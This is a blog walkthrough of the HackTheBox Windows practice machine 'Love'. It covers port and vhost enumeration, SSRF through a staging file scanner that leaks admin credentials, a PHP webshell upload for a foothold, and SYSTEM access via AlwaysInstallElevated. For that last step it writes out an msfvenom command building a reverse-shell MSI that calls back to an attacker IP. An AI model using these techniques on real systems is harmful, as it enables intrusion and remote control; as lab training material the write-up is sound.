---
title: "Hackthebox Love Walkthrough"
description: "Hackthebox Love Walkthrough"
date: 2026-11-08 09:30:41 +0530
categories: [Walkthrough]
tags: [hackthebox,Love,Walkthrough,Windows]
image :
    path : /assets/img/love/banner.png
---

- Love is a Windows Easy Level Machine . a `staging` vhost exposes a file-scanner that i abuse as an SSRF to read an internal service leaking the voting-system admin creds , the voting panel has a file-upload RCE for a shell as Phoebe , and `AlwaysInstallElevated` is set so a crafted MSI runs as SYSTEM .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows a lot of ports , a Voting System on port 80 , a couple of forbidden Apache services on 443 and 5000 , and the usual Windows stack .

```
$ nmap -sC -sV -p- 10.129.48.103 --min-rate=5000 -oN love.nmap

80/tcp    open  http   Apache httpd 2.4.46 (PHP 7.3.27)
|_http-title: Voting System using PHP
443/tcp   open  ssl/http Apache (403 Forbidden)
5000/tcp  open  http   Apache (403 Forbidden)
5985/tcp  open  http   Microsoft HTTPAPI httpd 2.0
```

![](/assets/img/love/20251220130114.png)

- the TLS cert on 443 names `staging.love.htb` , and a vhost fuzz confirms the `staging` subdomain .

```
$ ffuf -u "http://love.htb" -H "Host: FUZZ.love.htb" -w subdomains-top1million-5000.txt -fs 4388

staging                 [Status: 200, Size: 5357]
```

![](/assets/img/love/20251220131802.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- `staging.love.htb` has a "free file scanner" at `beta.php` that fetches a URL i give it . that's an SSRF , and the forbidden service on port 5000 is only forbidden from outside , so i point the scanner at `http://localhost:5000` .

![](/assets/img/love/20251220132203.png)

- the internal page is a password manager that leaks the voting-system admin credentials .

![](/assets/img/love/20251220134013.png)

```
admin : @LoveIsInTheAir!!!!
```

- logging into the voting admin panel , the candidate photo upload has no real validation , so i upload a PHP webshell and get a shell as Phoebe , then read user.txt .

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- winPEAS immediately flags that `AlwaysInstallElevated` is set to 1 in both HKLM and HKCU .

```
AlwaysInstallElevated set to 1 in HKLM!
AlwaysInstallElevated set to 1 in HKCU!
```

- that means any MSI i run installs with SYSTEM rights . i build a reverse-shell MSI with msfvenom , upload it , and run it with msiexec .

```
$ msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.69 LPORT=4433 -f msi -o shell.msi
C:\temp>msiexec /quiet /qn /i shell.msi
```

- the installer runs as SYSTEM and hands me a root shell .

![](/assets/img/love/20251220140728.png)

```
C:\WINDOWS\system32>whoami
nt authority\system
C:\WINDOWS\system32>type C:\Users\Administrator\Desktop\root.txt
```

- Love done . an SSRF in the staging file-scanner leaking internal admin creds , a file-upload RCE on the voting panel for the foothold , and `AlwaysInstallElevated` abused with a crafted MSI for SYSTEM .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
